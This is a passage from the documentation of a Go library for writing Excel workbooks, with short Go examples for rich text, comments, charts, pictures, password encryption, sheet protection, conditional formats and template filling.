if err := writer.WriteRows([]xlsx.Row{{Cells: []xlsx.Cell{{Value: note}}}}); err != nil {
	return err
}
```

You can use `RichText` in `WriteRows`, `WriteValues`, `WriteObjects`, `WriteHeaderRows` and the area rows of a template. The option `RichText` is not necessary for it. `RichText` copies the runs, so you can change your slice after the call. A wrong run causes an error in the call that writes the value.

| Method of `TextRun` | What it does |
|---|---|
| `Bold`, `Italic`, `Underline`, `Strike` | Adds the format. |
| `WithoutBold`, `WithoutItalic`, `WithoutUnderline`, `WithoutStrike` | Removes the format of the cell style. |
| `Color(hex)` | A hex color such as `#c00000`. |
| `FontSize(points)` | 1 to 409 points. |
| `Superscript`, `Subscript` | Moves the text up or down. |

For HTML, set `Options.RichText` or `TemplateWriterOptions.RichText`. It is `false` by default, and then the tags change nothing. `Convert` takes `Options.RichText`. The conversions take it in the field `Writer`.

| HTML tag | Format |
|---|---|
| `<b>`, `<strong>` | Bold |
| `<i>`, `<em>` | Italic |
| `<u>`, `<ins>` | Underline |
| `<s>`, `<strike>`, `<del>` | Strikethrough |
| `<sub>`, `<sup>` | Subscript, superscript |
| `<span>` | No format of its own. Use it with `style`. |

Each of these tags takes a `style` with `color`, `font-weight`, `font-style`, `text-decoration` and `font-size`. The colors are the colors of [Styles](#styles). `text-decoration: none` removes the underline and the strikethrough of an outer tag.

Know these points:

- **The cell style applies to each part.** A setting of a run has priority over it. In a template, the font of the marked cell applies.
- **Numbers and dates have no parts.** A cell type or `DetectNumbers` can make the cell a number, a boolean or a date. The format of the parts is then lost. A cell with a formula, a link, `data-value` or `data-type` has no parts.
- **Limits.** A cell has 1,024 runs at most. More runs from `RichText` cause an error. In HTML, the rest of the text then has the format of the cell. A cell keeps 32,767 characters in total.
- **HTML open tags.** A cell can have 256 open format tags. The writer ignores the next ones.
- **Characters.** A run border that cuts a UTF-8 character moves to the end of the character. A surrogate pair is not one character in a Go text, so do not put its halves in two runs.
- **`AsText` gives the plain text** of such a value. The reader gives the plain text of the cell.
- **Not supported:** a font name, a line height, lists and links in a part of a text. A `{{key}}` cell of a template outside the area takes no rich text: the error has the code `UNSUPPORTED_FEATURE`. The CSV writer and the conditional formats refuse rich text.

### Comments

A comment is a note on a cell. Excel shows a red mark in the cell and shows the note when the pointer is on it. Use `Comment(text).On(value)`.

```go
note := xlsx.Comment("Check this value").WithAuthor("Ann").WithSize(240, 120)
if err := writer.WriteRows([]xlsx.Row{{Cells: []xlsx.Cell{{Value: note.On(xlsx.Int(42))}}}}); err != nil {
	return err
}
if err := writer.WriteChunk(`<tr><td data-comment="Paid late">Bob</td><td>17</td></tr>`); err != nil {
	return err
}
```

You can use a commented value in `WriteRows`, `WriteValues`, `WriteObjects` and `WriteHeaderRows`. The value can be a text, a number, a boolean, a date, a formula, `RichText` or an empty value. For a link, use `OnLink(xlsx.Link(url))` in `WriteObjects`, or set `Cell.Link` with `On`.

| Make or change a note | HTML attribute | What it does |
|---|---|---|
| `Comment(text)` | `data-comment` | A note with plain text. |
| `RichComment(runs...)` | none | A note with runs. See [Rich text](#rich-text). |
| `WithAuthor(name)` | `data-comment-author` | A name, 255 characters at most. |
| `WithSize(width, height)` | `data-comment-width`, `data-comment-height` | The size of the box in CSS pixels, from 20 to 1,000. The default is 160 by 80. A 0 keeps the default of that side. |
| `Visible()` | none | Excel shows the note all the time. |

Know these points:

- **An empty text makes no comment.**
- **The call copies the note.** A later change of your slice has no effect.
- **On a merged area**, the comment is on the first cell.
- **A run without a format** has the default font of the workbook.
- **A bad size** causes an error in the call that writes the value. From HTML, the writer uses the default size and tells the `Logger` one time.
- **The box moves with its cell** and keeps its size. In the last rows of a sheet it moves up. At the last columns it goes to the left of the cell.
- **Limits.** A workbook has 65,536 comments and 67,108,864 characters of comment text at most. A sheet has 1,024 different authors at most. The writer keeps the first 32,767 characters of a text. See [Limits](#limits).
- **Not supported:** threaded comments, a picture or a color of the box, comments on a chart, and comments in a template writer. The CSV writer refuses a commented value. The reader and the conversions do not read comments.

### Line breaks in a cell

- `<br>` starts a new line in the cell. The start tag and the end tag of `<p>`, `<div>` and `<li>` also end the line in a cell that has text. So `<p>a</p>b` gives two lines, and `<p>a</p><p>b</p>` gives two lines also. Two `<br>` give one empty line. The writer removes spaces, tabs and line feeds directly before and after such a line break. `&nbsp;` stays.
- A line feed in the HTML source stays in the text. Excel shows it as a new line, and the row is higher.
- A carriage return in a text: other programs read it as a line feed. Our readers keep it.

### Merged cells

- `colspan` and `rowspan` become merged cells in Excel.
- A `rowspan` can continue from one `WriteChunk` call to the next. You can split the pages at any row.
- A `rowspan` that goes past the last row stops at the last row.
- A row with no cells is not written. For an empty row, write one empty cell: `xlsx.Row{Cells: []xlsx.Cell{{}}}`.

### Formulas, links and dropdown lists

#### Formulas

A formula is a text, with or without the first `=`. The cell value is the saved result. The workbook asks Excel to calculate all formulas when it opens. A formula has 8,192 characters at most.

```go
{Value: xlsx.Number(3), Formula: "B2*C2"}
```

In HTML, use `data-formula` on a cell: `<td data-formula="B2*C2">3</td>`.

LibreOffice does not decode text of the form `_xHHHH_`, for example `_x0041_`, in some places. These are a formula, the values of a drop-down list and the number format of a chart. The text there then shows `_x005F_`, and a formula with a sheet name of this form gives `#NAME?`. Excel shows both correctly.

#### Links

A link makes a `HYPERLINK` formula in the cell. The cell is blue and underlined, unless the style sets a color or an underline. The cell value is the shown text. Without a value, the shown text is the link. In HTML, the `href` of the first `<a>` in a cell is the link.

```go
{Value: xlsx.Text("Docs"), Link: "https://example.com/docs"}
{Value: xlsx.Text("Jump"), Link: "#Sheet2!A1"}
```

- The schemes `http`, `https`, `mailto`, `ftp` and `file` make a link. A link that starts with `#` goes to a cell. A link without a scheme, for example `page.html`, also makes a link. Other schemes, for example `javascript:`, make no link.
- A link with an empty text shows the address.
- A link has 255 characters at most. This is the Excel limit of `HYPERLINK`.
- A cell cannot have a formula and a link. This causes an error.

#### Dropdown lists

A dropdown list is in the header cell. It applies to the data rows of the column. Items cannot contain a comma. The items have 255 characters at most.

```go
{Value: xlsx.Text("Status"), List: []string{"Open", "Closed"}}
```

In HTML, use `data-list="Open, Closed"` on a `<th>`.

A dropdown list can also come from a formula. Use `ListFormula` on a header cell. The writer keeps the formula as it is. It does not split the formula at commas, and it has no limit of 255 characters. It has the formula limit of 8,192 characters. A header cell cannot have `List` and `ListFormula`. This causes an error.

```go
{Value: xlsx.Text("Unit"), ListFormula: "'Units'!$A$2:$A$9"}
```

By default, the range of a dropdown list ends at the last row that you write. `ListLastRow` sets the last row, up to 1,048,576. The range then does not depend on the rows that you write, so a template with only a header row gets its dropdown lists. `ListLastRow` works with `List` and `ListFormula`. It must be a row after the header row. A value of 0 means that you did not set it.

```go
{Value: xlsx.Text("Status"), List: []string{"Open", "Closed"}, ListLastRow: 1048576}
```

`ObjectColumn` has the same fields `ListFormula` and `ListLastRow`.

### Write objects

`WriteObjects` and `WriteObjectSeq` write one `map[string]any` for each row. Before the first row of a sheet, they also write the header row.

```go
columns := []xlsx.ObjectColumn{
	{Key: "name", Header: "Name"},
	{Key: "qty", Header: "Quantity", Type: xlsx.TypeNumber, Format: "#,##0"},
	{Key: "status", Header: "Status", List: []string{"new", "done"}},
	{Key: "total", Header: "Total"},
	{Key: "site", Header: "Site"},
}
objects := []map[string]any{{
	"name": "Pen", "qty": 1200, "status": "new",
	"total": xlsx.Formula("B2*2").WithResult(xlsx.Number(2400)),
	"site":  xlsx.Link("https://example.com").WithText(xlsx.Text("Example")),
}}
if err := writer.WriteObjects(objects, columns...); err != nil {
	return err
}
```

- Without columns, the columns are the keys of the first object, in alphabetical order.
- Use `xlsx.Formula` and `xlsx.Link` to make formula cells and link cells. No other value makes a formula or a link. A text such as `=1+1`, and a map with the key `formula`, stay data. A map or a slice becomes JSON text. This stops formula injection from data of users.
- A `nil` value gives an empty cell. A `time.Time` gives a date. An integer past 2^53 becomes text, so that it keeps all digits. The writer uses a `xlsx.Value` as it is.

### Pictures

The writer puts PNG, JPEG and GIF pictures on a sheet. A picture floats over the sheet. The writer anchors it to a cell, so it moves and changes size with the cell.

```go
png, err := os.ReadFile("thumbnail.png")
if err != nil {
	return err
}
thumbnail := xlsx.ImageBytes(png)
rows := []xlsx.Row{{Cells: []xlsx.Cell{
	{Value: xlsx.Text("Pen")},
	{Image: xlsx.Image(thumbnail).WithSize(48, 0).WithAlt("A blue pen")},
}}}
if err := writer.WriteRows(rows); err != nil {
	return err
}
```

- **Sources.** `ImageBytes(data)`, `ImageFile(path)`, `ImageReader(reader)` and `ImageDataURI("data:image/png;base64,...")` make an `ImageSource`. The bytes decide the type. The writer reads only the header of a picture. It never decodes the pixels.
- **In a cell.** Set `Cell.Image` to `Image(source)`. Add `.WithSize(width, height)` in CSS pixels (96 DPI) and `.WithAlt(text)`. A size of 0 means "not set". With no size, the picture has its natural size. With one size, the other side follows the shape of the picture. A picture that is too wide for its column, or too high for `MaxRowHeight`, becomes smaller and keeps its shape. The writer never makes a picture bigger. A row becomes higher for a tall picture. `text-align` and `vertical-align` of the cell place the picture in the cell.
- **In objects.** `WriteObjects` takes an `xlsx.Image(source)` value in a map.
- **On the sheet.** `writer.AddImage(source, "C3", xlsx.WithImageSize(120, 40), xlsx.WithImageOffset(4, 6), xlsx.WithImageAlt("Logo"))` puts a picture with a fixed size at a cell of the open sheet, for example a logo. The row heights do not change. The offset stays inside the cell.
- **In HTML.** An `<img>` in a `<td>` or `<th>` makes a picture. The writer reads `src`, `width`, `height` and `alt`. It decodes only `data:` URIs. The option `ResolveImage` gives the source for any other `src`. Without it, the writer skips the picture, and the text of the cell stays. The writer never opens a file and never uses the network for an HTML `src`. It calls `ResolveImage` one time for each different `src`.
- **A bad picture.** The writer skips a bad, unsupported or too big picture. The cell text stays. When the cell has no text, the `alt` text becomes the cell text. `Result.SkippedImages` counts the skipped pictures. With `OnImageError: xlsx.ImageErrorStop`, the writer stops with an `*ImageError` instead. A limit of the whole workbook (`MaxImages`, `MaxImageFiles`, `MaxImageTotalBytes`, the zip entry limit) always stops the export.
- **Equal pictures.** The writer keeps each different picture one time in the file. It finds equal pictures with SHA-256.
- **Memory.** The writer keeps no picture bytes in memory. See [Memory of the writer](#memory-of-the-writer).
- **Conversions.** `Convert`, the CSV and JSON conversions and `XlsToXlsx` write no pictures. The reader reads the rows of a file with pictures and ignores the pictures.

The error `*ImageError` has `Code`, `Message` and `Err`. The causes of each code are in [Errors](#errors). `IsSingleImage()` tells whether a code is about one picture.

### Charts

The writer puts column, bar, line and pie charts on a sheet. A chart reads the cells of a data sheet. The writer does not copy the data, so a chart uses no extra memory.

```go
columns := []xlsx.ObjectColumn{
	{Key: "month", Header: "Month"},
	{Key: "revenue", Header: "Revenue", Type: xlsx.TypeNumber},
	{Key: "cost", Header: "Cost", Type: xlsx.TypeNumber},
}
if err := writer.WriteObjects(sales, columns...); err != nil {
	return err
}
err := writer.AddChart("F2", xlsx.Chart{
	Type:       xlsx.ChartColumn,
	Categories: "A",
	Series:     []xlsx.ChartSeries{{Values: "B"}, {Values: "C"}},
	Title:      "Revenue and cost",
	YAxisTitle: "Amount",
})
if err != nil {
	return err
}
if err := writer.AddSheet("Summary", xlsx.AtPosition(0)); err != nil {
	return err
}
err = writer.AddChart("A1", xlsx.Chart{
	Type:       xlsx.ChartPie,
	DataSheet:  "Sheet1",
	Categories: "A",
	Series:     []xlsx.ChartSeries{{Values: "B"}},
	DataLabels: xlsx.LabelsPercent,
})
if err != nil {
	return err
}
```

Add a chart with `AddChart(cell string, chart Chart) error`. The fields of `Chart` are in [`AddChart`](#addchartcell-chart).

#### Series data

`Values` and `Categories` take one of these:

- A column letter, for example `"B"`. The chart uses all data rows of the data sheet. The writer sets the last row when the data sheet closes, so you do not need to know the row count.
- A range of one column or one row, for example `"B2:B13"` or `"B3:E3"`. Use capital letters and no sheet name. A range of more than one column and more than one row causes an error.
- `Key` and `CategoriesKey` give the column of that `WriteObjects` key. Call `WriteObjects` first. A key means the column where it was first placed. If a later `WriteObjects` call on the same sheet places the key in another column, the key is ambiguous and causes `CodeBadRange`. If a later call puts a different key in a column, both keys are ambiguous. The writer keeps the keys of all finished sheets together up to a limit. See [Limits](#limits). Past this limit, a key of a later sheet causes `CodeBadRange`. Use a column letter then.

The name of a series is the last header cell of its column, when the sheet has header rows. Set `Name` to use your own text. A range has no automatic name. A series gets a color from the Office palette: `4472C4`, `ED7D31`, `A5A5A5`, `FFC000`, `5B9BD5`, `70AD47`, and then the same colors again. Set `Color: "#RRGGBB"` to change it. A pie chart has no series color: Excel colors each slice.

#### The data sheet

The data sheet must be the open sheet or a sheet that is already complete. The writer cannot point a chart at a sheet that does not exist yet. To make a summary sheet with the charts at the first tab, write the data sheet first. Then call `AddSheet("Summary", xlsx.AtPosition(0))` and add the charts with `DataSheet: "Sheet1"`.

#### No cached values

The file has no cached chart values. Excel, LibreOffice and Google Sheets read the cells and draw the chart. **macOS Quick Look and Numbers show an empty chart**, because they do not read the cells. If your users open the file in one of these programs, do not use charts.

#### Rules

The error `*ChartError` has `Code` and `Message`. `Error()` starts with `xlsx: `. An error stops the export, like other errors of the writer. An old file at the path does not change, and each later call fails, also `Close`. You cannot skip a bad chart and continue.

- A chart and a picture on the same sheet share one drawing. A workbook with charts and no pictures makes no picture store. `Result.Images` is 0.
- The reader ignores charts. `ReadRows` gives the same rows with and without charts.
- This version has no percent stacked, area, scatter or doughnut charts. It has no second axis, axis limits, trend lines, 3D, colors for single points, charts on their own sheet or cached values.

### Write a file with a password

Set `Options.Password`. Excel and LibreOffice then ask for this password when a person opens the file. The library uses AES with a key of 256 bits and SHA-512, as Excel does (agile encryption). For a filled template, set `TemplateWriterOptions.Password`.

**An empty `Password` means no password.** The writer then makes a plain file and gives no error. A variable that is not set must not give a plain file, so do the check in the example.

```go
func writeProtected(path string, rows []xlsx.Row) error {
	password := os.Getenv("REPORT_PASSWORD")
	if password == "" {
		return errors.New("REPORT_PASSWORD is not set")
	}
	writer, err := xlsx.CreateFile(path, xlsx.Options{Password: password})
	if err != nil {
		return err
	}
	defer writer.Abort(nil)
	if err := writer.WriteRows(rows); err != nil {
		return err
	}
	_, err = writer.Close()
	return err
}
```

- **Calls.** `NewWriter`, `CreateFile` and `Convert` take `Options.Password`. The conversions to `.xlsx` take it in the field `Writer` of their options. `NewWriter` and `CreateFile` of a template take `TemplateWriterOptions.Password`. `NewCSVWriter` and the conversions to CSV or JSON write no workbook, so they have no password.
- **The password.** It has 1 to 255 UTF-16 units. The library refuses `VelvetSweatshop`, because Excel opens such a file without a question. A bad value is an error before the first byte of output, and an old file stays. The library does not normalize the text. The password is for the whole workbook.
- **A source with a password does not protect the output.** A conversion or a filled template writes a plain file, unless you set the password of the output.
- **Temporary files.** The writer encrypts the package before it writes it to a temporary file. It also encrypts the temporary files of pictures and drawings. The password does not change the temporary copies of an input, for example of a stream that you read. Such a copy of a plain input is plain.
- **When the bytes arrive.** The output gets its first byte in `Close`. A stream or an HTTP response gets no data while you write rows.
- **Disk space.** The temporary folder holds one copy of the package until `Close` ends. `Options.TempDir` sets the folder. A template writer uses the system temporary folder.
- **Size.** A file with a password holds a package of 2,097,152,000 bytes at most. A larger export stops with `*WorkbookLimitError`.
- **Cost.** The password adds the time for the key (100,000 rounds of SHA-512) and for the encryption of the file. The writer does not hold the package in memory.
- **A lost password cannot be found again.** Keep it in a safe place.
- **What the password does not do.** It does not prove who made the file. A short or common password does not protect the file, because a person can try many passwords on a copy.

### Protect a sheet

`Options.Protection` protects the first sheet against changes, as "Protect Sheet" in Excel does. A person can then change the unlocked cells only.

```go
writer, err := xlsx.CreateFile("budget.xlsx", xlsx.Options{
	Protection: &xlsx.SheetProtection{Password: "edit", AllowSort: true, AllowAutoFilter: true},
	AutoFilter: true,
})
if err != nil {
	return err
}
defer writer.Abort(nil)
objects := []map[string]any{{"name": "Rent", "amount": 1200}, {"name": "Power", "amount": 90}}
if err := writer.WriteObjects(objects,
	xlsx.ObjectColumn{Key: "name", Header: "Name"},
	xlsx.ObjectColumn{Key: "amount", Header: "Amount", Style: xlsx.Style{Locked: xlsx.LockOff}},
); err != nil {
	return err
}
if _, err := writer.Close(); err != nil {
	return err
}
```

**Sheet protection is not security.** It stops an accident. Each person can remove it, and each program can read the cells. To protect the content, use `Options.Password`. The two passwords are different: see [Write a file with a password](#write-a-file-with-a-password).

- **Value.** `nil` does not protect. `&xlsx.SheetProtection{}` protects without a password.
- **Password.** `SheetProtection.Password` has 1 to 255 UTF-16 units. Excel asks for it when a person removes the protection. It does not stop a person who opens the file. An empty text means no password.
- **One sheet.** Each sheet has its own protection. `Options` sets it for the first sheet, and `xlsx.WithProtection` in `AddSheet` for a new sheet. `xlsx.WithoutProtection()` turns off the field of `Options` for the first sheet, when `AddSheet` comes before the first row. `Convert` and the conversions to `.xlsx` take the field too, and each new sheet of an overflow gets it. The protection of a source sheet is not copied.
- **Other calls.** The template writer and the command line do not have this option.

All `Allow` fields are `false` by default. The two `Deny` fields are also `false`, so a person can select all cells.

| Field | With `true`, a person can |
|---|---|
| `AllowFormatCells`, `AllowFormatColumns`, `AllowFormatRows` | Format cells, columns or rows. |
| `AllowInsertColumns`, `AllowInsertRows`, `AllowInsertHyperlinks` | Insert columns, rows or links. |
| `AllowDeleteColumns`, `AllowDeleteRows` | Take out columns or rows. |
| `AllowSort` | Sort a range of unlocked cells. |
| `AllowAutoFilter` | Use the filter buttons. |
| `AllowPivotTables` | Use pivot tables. |
| `AllowEditObjects`, `AllowEditScenarios` | Change pictures, charts and other objects, or scenarios. |

`DenySelectLockedCells` and `DenySelectUnlockedCells` stop the selection of these cells.

To unlock cells, use one of these:

| Cells | How |
|---|---|
| One cell of `WriteRows` | `Style: xlsx.Style{Locked: xlsx.LockOff}` |
| The data cells of a column of `WriteObjects` | `Style: xlsx.Style{Locked: xlsx.LockOff}` in the `ObjectColumn` |
| A column of the sheet | `Columns: []xlsx.Column{{Locked: xlsx.LockOff}}` |
| A cell or a row of HTML | `data-locked="false"` on `<td>`, `<th>` or `<tr>` |

- A cell has priority over its row, and a row has priority over its column. `LockOn` and `data-locked="true"` lock a cell again.
- `Locked` has an effect only on a sheet with protection.
- `Columns` unlocks the cells that the writer makes in the column, also the header cell. A cell that the writer does not write stays locked, for example a cell below the last row.
- Unlock all columns of a merged cell. With one locked column in it, Excel takes a new value but does not clear the cell.

Sort and filter:

- Excel sorts a range on a protected sheet only when each cell of the range is unlocked. `AllowSort` alone is often not enough.
- The filter buttons do not work on a protected sheet without `AllowAutoFilter`.
- With `DenySelectUnlockedCells`, Excel does not let a person select any cell.

A filled template keeps the protection of the template and the unlocked cells of the marked row.

The writer computes the hash of a password with 100,000 rounds of SHA-512. It does this one time for sheets that follow each other with the same password.

**Not supported:** protection of the workbook structure, protected ranges that you add, and hidden formulas.

### Conditional formats

`Options.ConditionalFormats` changes how cells look, from their value. Excel applies the rules, so they follow each later change of a value.

```go
writer, err := xlsx.CreateFile("sales.xlsx", xlsx.Options{
	ConditionalFormats: []xlsx.ConditionalFormat{
		xlsx.CellValueFormat("B2:B", xlsx.OperatorGreaterThan, xlsx.Int(1000)).
			WithStyle(xlsx.ConditionalStyle{Color: "#9c0006", BackgroundColor: "#ffc7ce"}),
		xlsx.ColorScaleFormat("C2:C", xlsx.ScaleMin("#f8696b"), xlsx.ScalePercentile(50, "#ffeb84"), xlsx.ScaleMax("#63be7b")),
		xlsx.DataBarFormat("D2:D", "#638ec6"),
	},
})
if err != nil {
	return err
}
defer writer.Abort(nil)
if err := writer.WriteObjects([]map[string]any{
	{"region": "North", "sales": 1500, "score": 71, "stock": 12},
	{"region": "South", "sales": 800, "score": 44, "stock": 30},
}, xlsx.ObjectColumn{Key: "region"}, xlsx.ObjectColumn{Key: "sales"}, xlsx.ObjectColumn{Key: "score"}, xlsx.ObjectColumn{Key: "stock"}); err != nil {
	return err
}
if _, err := writer.Close(); err != nil {
	return err
}
```

| Constructor | What it does |
|---|---|
| `CellValueFormat(range, operator, values...)` | A cell that matches the rule gets the style of `WithStyle`. `WithStopIfTrue` stops the rules below this one for that cell. |
| `ColorScaleFormat(range, points...)` | Each cell gets a fill color between 2 or 3 colors, from its value. |
| `DataBarFormat(range, color)` | Each cell gets a bar. A larger value gives a longer bar. |

**Order.** The first rule of the list is the strongest. A rule has priority over the style of the cell.

**Ranges.** `WithMoreRanges` adds ranges to a rule. A rule has 1 to 64 ranges.

| Range | Cells |
|---|---|
| `"C2:E50"` | These cells. |
| `"C2:C"`, `"C2:E"` | From row 2 to the last row of the sheet. The writer knows this row when it completes the sheet. |

- The writer leaves out an open range that starts below the last row. It leaves out a rule with no range left.
- A relative reference in a formula, such as `H1`, counts from the top left corner of the box around all ranges of the rule. With more than one range, use absolute references such as `$H$1`.

**Operators:** `OperatorLessThan`, `OperatorLessThanOrEqual`, `OperatorGreaterThan`, `OperatorGreaterThanOrEqual`, `OperatorEqual`, `OperatorNotEqual`, `OperatorBetween` and `OperatorNotBetween`. The last two take two values.

**Values** are `Value` types, as in cells:

- `Number` or `Int`. The size must be less than 1e308. A number other than 0 with a size below 2.2250738585072014e-308 is an error. An `Int` past 2^53 (9,007,199,254,740,992), or below -2^53, is an error too. Use `Number(float64(id))` for the nearest number, or `Text`.
- `Text` of 255 UTF-16 units at most. Excel ignores the case when it compares texts.
- `Bool`.
- `Date` from 1900-03-01. It uses `Options.Location`.
- `Formula("$H$1").Value()`, with or without the leading `=`. A `Text` is always a text.

**Style.** `ConditionalStyle` has `Color`, `BackgroundColor`, `FontWeight` (`"normal"` or `"bold"`), `Italic`, `Underline` and `Strike`. `Italic` is `ItalicOn` or `ItalicOff`. `Underline` and `Strike` have the same two values: `UnderlineOn`, `UnderlineOff`, `StrikeOn` and `StrikeOff`. Set one field or more. A color is hex text: `#rgb`, `#rrggbb` or `#aarrggbb`, with or without `#`. A color name is an error.

**Points** of a color scale. Give two points (the minimum and the maximum) or three points (with a middle point).

| Constructor | Where |
|---|---|
| `ScaleMin(color)` | The first point only. |
| `ScaleMax(color)` | The last point only. |
| `ScaleNumber(number, color)`, `ScaleDate(moment, color)` | Each point |
| `ScalePercent(percent, color)` | Each point |
| `ScalePercentile(percentile, color)`, from 0 to 100 | Each point |
| `ScaleFormula(formula, color)` | Each point |

**Sheets and calls.** `Options` sets the rules of the first sheet, and `xlsx.WithConditionalFormats` in `AddSheet` sets the rules of a new sheet. `WithConditionalFormats()` without a rule turns off the field of `Options` for the first sheet, when `AddSheet` comes before the first row. `Convert` and the conversions to `.xlsx` take the field too. Each new sheet of an overflow gets the rules, with its own last row. The rules of a source file are not copied. The template writer and the command line do not have this option. The rules of a template move and grow with the area.

Know these points:

- **A formula from a stranger.** The library does not parse a formula. With a wrong formula, Excel can refuse to open the file. Do not put text from a person you do not trust into a formula. This is the same risk as with `Formula`.
- **Limits of a formula.** Excel refuses a file with a text of more than 255 characters inside a formula. The file format specification forbids unions, array constants and references to other files in the newer form of a rule. Do not use them.
- **Not supported:** icon sets, top 10 rules, text rules, formula rules, and the data bar of Excel 2010 (solid fill, negative axis).
- **Data bars** look like the bars of Excel 2007. The bar has a gradient, and the smallest value still has a short bar.

### Fill a template

Use a template when a person or a designer owns the look of the file. The template has the logo, the header, the number formats, the formulas and the charts. Your program writes only the rows. The output is an `.xlsx` file. The library copies every part of the template that your rows do not change, and it does not hold the rows in memory.

This is the layout of a template. The cells in `{{...}}` are markers.

| Row | A | B | C | D |
|---|---|---|---|---|
| 1 | **Invoice** | | | |
| 2 | Customer | `{{customer}}` | | |
| 3 | **Grand total** | | | `=SUM(D6:D6)` |
| 4 | | | | |
| 5 | **Item** | **Quantity** | **Unit price** | **Line total** |
| 6 | `{{item}}` | `{{quantity}}` | `{{price}}` | `=B6*C6` |
| 7 | **Total** | `=SUM(B6:B6)` | | `=SUM(D6:D6)` |

Row 2 has a single value. Row 6 is the area: the row that your program repeats. Row 7 is below the area. Row 3 is above the area and has a total of the area.

```go
template, err := xlsx.OpenTemplate("invoice.xltx", xlsx.TemplateOptions{})
if err != nil {
	return err
}
defer template.Close()

invoice, err := template.CreateFile("invoice.xlsx", xlsx.TemplateWriterOptions{
	Values: map[string]any{"customer": "PT Maju"},
})
if err != nil {
	return err
}
if err := invoice.WriteObjects(sales); err != nil {
	return err
}
result, err := invoice.Close()
if err != nil {
	return err
}
fmt.Println(result.Rows, result.FirstRow, result.LastRow)
```

`sales` is your data. It is a slice of maps such as `map[string]any{"item": "Pump", "quantity": 2, "price": 150.0}`. Call `WriteObjects` once for each page of rows. A key of a map goes to the column of the marker with the same key. The writer skips a key that is not in the template. A missing key gives an empty cell with the style of the template cell.

After 1,000 lines, the file looks like this:

| Row | What it holds |
|---|---|
| 2 | `PT Maju` in column B |
| 3 | `Grand total` and `=SUM(_fill_1)` (the formula bar shows the name `_fill_1`, which stands for `D6:D1005`) |
| 5 | The header |
| 6 to 1005 | Your 1,000 lines. Each line has the style of row 6, and the formula `=B6*C6` becomes `=B7*C7`, `=B8*C8` and so on. |
| 1006 | `Total`, `=SUM(B6:B1005)` and `=SUM(D6:D1005)`. This row was row 7 in the template. |

One `OpenTemplate` call can serve many writers. Each `NewWriter` or `CreateFile` call makes one file. Call `template.Close()` when you finish. If your own code fails before `Close`, call `Abort(err)` on the writer. An old file at the path does not change. If a call of the writer fails, the writer aborts itself.

The template can come from a path (`OpenTemplate`), from an `io.ReaderAt` with a size (`OpenTemplateReader`) or from an `io.Reader` (`OpenTemplateStream`). The stream goes to a temporary file, and `template.Close()` removes the file. Use any `.xlsx` or `.xltx` file that you save in Excel.

The program [`examples/26-fill-template`](https://github.com/faber-eng/xlsx-tools-go/tree/main/examples/26-fill-template) fills an invoice with the rows of a database table, in pages of 10 rows.

#### No rows

If you write no row, the file still has the template row. The cells of the markers are empty, and the cells with a formula or a constant keep them. The rows below do not move. `Close` gives `Rows: 0`, `MovedRows: 0`, and `FirstRow` and `LastRow` of the template row (row 6 in the example above). Each item of `Areas` has `Rows: 0`. An area that you did not write to also has `Rows: 0` and keeps its template row. A formula that sums the area reads this one row. It gives the sum of the empty row, which is 0.

#### Make your own template in Excel

1. Make the sheet as you want it to look. Put the title, the header, the totals and the charts where you want them.
2. Click the cell of the first column of the area. Type `{{item}}`, or the key of your data. Do the same in the other cells of the same row. Give each cell the style that your lines need: the number format, the borders, the fill.
3. Add formulas in the same row when a column is a calculation, for example `=B6*C6`.
4. Save the file as `.xlsx` or as `.xltx` (Excel Template). The output is always an `.xlsx` file.

The rules for a marker:

- The cell holds only the marker. `{{date}}` is a marker. `Date: {{date}}`, `{{ date }}` and `{{first}} {{last}}` are not markers. The library does not support a marker inside a text. The first and the last character of a key are not white space. White space is a space, a no-break space or any other Unicode white space. An invisible character at an end of a key has the same rule. It also cannot be next to the first dot of a key (`{{items.price}}`). Examples are a zero width space, a zero width joiner, a word joiner, a soft hyphen and a direction mark. Such a cell stays plain text. If `{{date}}` looks right but the library does not find it, type the cell again. A copy from a web page or a chat can add such a character. A key of only white space is not a marker. A space inside the key is fine: `{{first name}}` is a marker.
- The key has no `{`, no `}` and no control character. The key length has a limit. See [Limits](#limits).
- The marker is text. It can be a shared string, an inline string or a text result.
- One key can be in more than one column of the area row. Each of these columns gets the value, with the style of its own cell. A formula such as `=B6` in the area row also repeats a value.
- The markers of the area are in one row. If your template has no marker, `OpenTemplate` fails with `TemplateNoArea`.

Without markers, name the area in the call. `TemplateOptions{Area: xlsx.TableArea("Sales")}` uses the first data row of the table `Sales`, and the table columns are the keys. `TemplateOptions{Area: xlsx.CellArea("Data", "A5")}` uses row 5 of the sheet `Data`, and you write rows by position with `WriteRows` or `WriteValues`. `TemplateOptions{Sheet: "Data"}` lets only this sheet hold an area.

#### Single values

A `{{key}}` cell whose key is in `TemplateWriterOptions.Values` is a single value. It can be on any sheet, above or below the area. The library writes the value with the style of the cell. A string, a number, a `time.Time`, a `bool` and a `Value` work. `xlsx.Formula(...)` and `xlsx.Link(...)` work too.

```go
invoice, err := template.NewWriter(output, xlsx.TemplateWriterOptions{
	Values:   map[string]any{"customer": "PT Maju", "date": time.Now()},
	Location: time.UTC,
})
if err != nil {
	return err
}
defer invoice.Abort(nil)
```

`NewWriter` does not close the output. `defer invoice.Abort(nil)` stops a writer that you did not close. After `Close`, it does nothing.

How the library picks the areas: a key that is in `Values` is a single value. A key with an area name, `{{sales.amount}}`, belongs to the area `sales`. All other keys belong to the default area. A single value in the row of an area gives `TemplateBadArea`. Markers that are not in `Values` can be in more than one row. Then `NewWriter` or `CreateFile` fails with `TemplateBadArea`, and the message names the rows and the sheets. Give the single values in `Values`, or write the area keys as `{{area.key}}`.

A key in `Values` is a single value also when its value is `nil`. The cell is then empty and keeps the style of the template cell.

#### Several areas

Give each area a name with `{{name.key}}`. A plain `{{key}}` row is the area `default`. The first dot splits the name from the key. Do not type a space next to this dot: `{{items. price}}` is the key ` price` with a space, and it does not get the value of `price`.

| Row | A | B |
|---|---|---|
| 3 | `{{sales.date}}` | `{{sales.amount}}` |
| 4 | Sales total | `=SUM(B3:B3)` |
| 8 | `{{costs.name}}` | `{{costs.amount}}` |
| 9 | Costs total | `=SUM(B8:B8)` |

```go
report, err := template.CreateFile("report.xlsx", xlsx.TemplateWriterOptions{})
if err != nil {
	return err
}
salesArea, err := report.Area("sales")
if err != nil {
	return errors.Join(err, report.Abort(err))
}
if err := salesArea.WriteObjects(sales); err != nil {
	return err
}
costsArea, err := report.Area("costs")
if err != nil {
	return errors.Join(err, report.Abort(err))
}
if err := costsArea.WriteObjects(costs); err != nil {
	return err
}
if _, err := report.Close(); err != nil {
	return err
}
```

- The key of `WriteObjects` has no area name. For `{{sales.amount}}`, the key is `amount`.
